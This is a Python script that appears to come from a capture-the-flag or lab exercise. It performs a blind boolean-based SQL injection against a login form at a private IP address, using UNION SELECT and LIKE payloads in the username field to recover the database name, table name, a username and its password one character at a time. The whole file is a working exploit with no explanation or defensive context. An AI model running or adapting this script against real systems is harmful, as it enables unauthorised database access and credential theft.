#!/usr/bin/python3
import requests

characters = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ1234567890_-=+[]{}:;<>,./?| '
url = 'http://10.10.50.107/index.php'
headers = {
    'Host': '10.10.50.107',
    'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
    'Accept-Language': 'en-US,en;q=0.5',
    'Accept-Encoding': 'gzip, deflate, br',
    'Content-Type': 'application/x-www-form-urlencoded',
    'Origin': 'http://10.10.50.107',
    'Connection': 'close',
    'Referer': 'http://10.10.50.107/index.php',
    'Upgrade-Insecure-Requests': '1'
}
database_name = ''
table_name = ''
username = ''
password = ''

state = 1
while state < 5:
    for char in characters:
        if state == 1:
            query = f"' UNION SELECT 1,2,3,4 where database() like '{database_name+char}%'-- -"
        elif state == 2:
            query = f"' UNION SELECT 1,2,3,4 FROM information_schema.tables WHERE table_schema = '{database_name}' and table_name like '{table_name+char}%'-- -"
        elif state == 3:
            query = f"' UNION SELECT 1,2,3,4 from {table_name} where username like '{username+char}%' and username != 'hello'-- -"
        elif state == 4:
            query = f"' UNION SELECT 1,2,3,4 from {table_name} where username = '{username}' and  password like BINARY'{password+char}%'-- -"

        data = {
            'username': query,
            'password': 'abc'
        }

        response = requests.post(url, headers=headers, data=data, allow_redirects=True)

        if 'Hello there!' in response.text:
            if state == 1:
                database_name += char
            elif state == 2:
                table_name += char
            elif state == 3:
                username += char
            elif state == 4:
                password += char
            break

        if char == characters[-1]:
            print('\033[K')
            if state == 1:
                print(f"Database name\t: {database_name}")
            elif state == 2:
                print(f"Table name\t: {table_name}")
            elif state == 3:
                print(f"Username\t: {username}")
            elif state == 4:
                print(f"Password\t: {password}")
            state = state + 1

        if char != "\n":
            if state == 1:
                print(f"Database name\t: {database_name+char}", end='\r')
            elif state == 2:
                print(f"Table name\t: {table_name+char}", end='\r')
            elif state == 3:
                print(f"Username\t: {username+char}", end='\r')
            elif state == 4:
                print(f"Password\t: {password+char}", end='\r')
